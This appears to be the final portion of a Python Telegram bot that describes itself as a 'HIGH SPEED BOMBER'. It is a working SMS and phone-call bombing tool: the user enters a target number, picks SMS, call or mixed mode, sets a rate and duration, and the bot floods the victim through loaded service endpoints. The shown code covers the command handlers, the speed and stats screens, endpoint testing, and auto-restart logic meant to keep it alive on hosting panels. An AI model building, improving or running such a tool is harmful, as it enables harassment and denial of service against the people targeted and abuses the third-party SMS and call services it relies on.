async def cb_screen(cb: CallbackQuery):
    what = cb.data.split(":", 1)[1]
    uid = cb.from_user.id

    if what in ("sms", "call", "mix"):
        user_state[uid] = {"step": "number", "mode": what, "msg": cb.message}
        await cb.answer()
        txt, kb = scr_mode(what)
        await safe_edit(cb, txt, kb)
        return

    if what == "speed":
        await cb.answer()
        txt, kb = scr_speed()
        await safe_edit(cb, txt, kb)
        return

    if what == "stats":
        await cb.answer()
        txt, kb = scr_stats()
        await safe_edit(cb, txt, kb)
        return

    if what == "guide":
        await cb.answer()
        txt, kb = scr_guide()
        await safe_edit(cb, txt, kb)
        return

    if what == "stop":
        ok = await engine.stop()
        await cb.answer(sc("stopped" if ok else "no job"))
        txt = summary_text() if ok else "no job running."
        await safe_edit(cb, txt, InlineKeyboardMarkup(inline_keyboard=[back_row()]))
        return

    if what == "test":
        if engine.running:
            await cb.answer(sc("STOP first"), show_alert=True)
            return
        target = engine.target or "9999999999"
        await cb.answer()
        await safe_edit(
            cb,
            f"🧪 <b>test api</b>\n"
            f"{len(engine.sms_eps) + len(engine.call_eps)} endpoints · <code>{target}</code>\n\n"
            "⏳ testing... 15–40s",
            InlineKeyboardMarkup(inline_keyboard=[back_row()]),
        )
        if isinstance(cb.message, Message):
            await run_diag(cb.message, target)
        return

    await cb.answer()


@dp.callback_query(F.data == "refresh")
async def cb_refresh(cb: CallbackQuery):
    await cb.answer()
    engine.sample_rate()
    await safe_edit(cb, live_text(), live_kb() if engine.running else None)


@dp.callback_query(F.data == "stop")
async def cb_stop(cb: CallbackQuery):
    ok = await engine.stop()
    await cb.answer(sc("stopped" if ok else "no job"))
    if ok:
        engine.sample_rate()
        await safe_edit(cb, summary_text(), InlineKeyboardMarkup(inline_keyboard=[back_row()]))
    else:
        await safe_edit(cb, "no job running.", InlineKeyboardMarkup(inline_keyboard=[back_row()]))


@dp.callback_query(F.data.startswith("spd:"))
async def cb_speed_set(cb: CallbackQuery):
    try:
        _, name, rps = cb.data.split(":")
        rps = int(rps)
    except Exception:
        await cb.answer()
        return
    engine.set_speed(name, rps)
    await cb.answer(sc(f"speed {name} · {rps}/s"))
    txt, kb = scr_speed()
    await safe_edit(cb, txt, kb)


@dp.callback_query(F.data.startswith("go:"))
async def cb_go(cb: CallbackQuery, bot: Bot):
    try:
        _, mode, sec = cb.data.split(":")
        sec = int(sec)
    except Exception:
        await cb.answer()
        return

    st = user_state.get(cb.from_user.id)
    if not st or not st.get("target"):
        await cb.answer(sc("send number first"), show_alert=True)
        return
    if engine.running:
        await cb.answer(sc("STOP first"), show_alert=True)
        return

    ok, err = await engine.start(st["target"], mode, engine.rps, sec, engine.speed_name)
    if not ok:
        await cb.answer(sc(err[:190]), show_alert=True)
        return

    user_state.pop(cb.from_user.id, None)
    await cb.answer(sc("started 🚀"))

    if isinstance(cb.message, Message):
        try:
            await cb.message.edit_text(sc(live_text()), reply_markup=live_kb())
            msg = cb.message
        except Exception:
            msg = await cb.message.answer(sc(live_text()), reply_markup=live_kb())
        asyncio.create_task(live_updater(bot, msg.chat.id, msg.message_id))


# ----------------------------------------------------------------------------
# main
# ----------------------------------------------------------------------------
async def housekeeping():
    while True:
        await asyncio.sleep(30)
        try:
            gc.collect()
        except Exception:
            pass


def _health_port_candidates():
    """Panel ka port env se lo + common ports bhi try karo."""
    cands = []
    for k, v in os.environ.items():
        if "PORT" in k.upper():
            s = (v or "").strip()
            if s.isdigit():
                p = int(s)
                if 0 < p < 65536 and p not in cands:
                    cands.append(p)
    for p in (8080, 8000, 3000, 5000, 10000, 9000, 8001, 4000, 3001):
        if p not in cands:
            cands.append(p)
    return cands


async def _health_server():
    """Panel ke liye tiny port(s) — sab candidate port kholo jo bind ho jaye."""

    async def _handle(reader, writer):
        try:
            await asyncio.wait_for(reader.read(2048), timeout=3)
            writer.write(
                b"HTTP/1.1 200 OK\r\n"
                b"Content-Type: text/plain\r\n"
                b"Content-Length: 2\r\n"
                b"Connection: close\r\n\r\nok"
            )
            await writer.drain()
        except Exception:
            pass
        finally:
            try:
                writer.close()
            except Exception:
                pass

    opened = 0
    for host in ("0.0.0.0", "::"):
        for port in _health_port_candidates():
            try:
                await asyncio.start_server(_handle, host, port, backlog=128)
                opened += 1
                print(f"health server listening on {host}:{port}", flush=True)
            except Exception as ex:
                print(f"health {host}:{port} skip: {repr(ex)[:80]}", flush=True)
    if not opened:
        print("health server: koi port nahi khula", flush=True)
        return
    while True:
        await asyncio.sleep(3600)


async def _heartbeat():
    """Har 60s console me ek line — pata chale bot kitni der jinda raha."""
    t0 = time.time()
    while True:
        await asyncio.sleep(60)
        rss = "?"
        try:
            for line in open("/proc/self/status"):
                if line.startswith("VmRSS"):
                    rss = line.split(":", 1)[1].strip()
                    break
        except Exception:
            pass
        print(f"alive {int(time.time() - t0)}s rss={rss}", flush=True)


async def main():
    global engine

    # sabse pehle panel ka port kholo (warna panel health check fail karke stop kar deta hai)
    hs = asyncio.create_task(_health_server())

    token = _load_token()
    if not token:
        print("ERROR: token.txt me bot token nahi mila.")
        hs.cancel()
        return

    try:
        sms_eps, call_eps = load_services()
    except Exception as ex:
        print("load_services failed:", repr(ex)[:200])
        sms_eps, call_eps = [], []
    try:
        providers = load_providers()
    except Exception as ex:
        print("load_providers failed:", repr(ex)[:200])
        providers = []
    engine = Engine(sms_eps, call_eps, providers)

    print(f"services: sms={len(engine.sms_eps)} call={len(engine.call_eps)} providers={len(providers)}")

    bot = make_bot(token)
    try:
        await bot.delete_webhook(drop_pending_updates=True)
    except Exception:
        pass
    try:
        await bot.set_my_commands([
            BotCommand(command="start", description=sc("main menu")),
            BotCommand(command="speed", description=sc("speed set")),
            BotCommand(command="stats", description=sc("live stats")),
            BotCommand(command="stop", description=sc("stop")),
            BotCommand(command="diag", description=sc("test endpoints")),
            BotCommand(command="providers", description=sc("provider status")),
            BotCommand(command="guide", description=sc("guide")),
        ])
    except Exception:
        pass
    try:
        await bot.set_my_description(sc("⚡ HIGH SPEED BOMBER\n👑 Sawan · @UR_SAVAN"))
        await bot.set_my_short_description(sc("⚡ bomber · Sawan"))
    except Exception:
        pass

    try:
        asyncio.get_running_loop().set_exception_handler(lambda l, c: None)
    except Exception:
        pass

    hk = asyncio.create_task(housekeeping())
    hb = asyncio.create_task(_heartbeat())
    try:
        while True:
            try:
                await dp.start_polling(bot)
                await asyncio.sleep(1)
            except asyncio.CancelledError:
                break
            except Exception as ex:
                print("polling error:", repr(ex)[:200])
                await asyncio.sleep(3)
                try:
                    await bot.delete_webhook(drop_pending_updates=True)
                except Exception:
                    pass
    finally:
        try:
            hs.cancel()
        except Exception:
            pass
        hk.cancel()
        hb.cancel()
        await engine.stop()
        if engine.session and not engine.session.closed:
            await engine.session.close()
        await bot.session.close()


if __name__ == "__main__":
    # never exit: hosting panels abort auto-restart after a crash (600s lockout)
    while True:
        try:
            asyncio.run(main())
        except KeyboardInterrupt:
            break
        except BaseException as ex:
            print("fatal:", repr(ex)[:300])
            traceback.print_exc()
        try:
            time.sleep(5)
        except KeyboardInterrupt:
            break
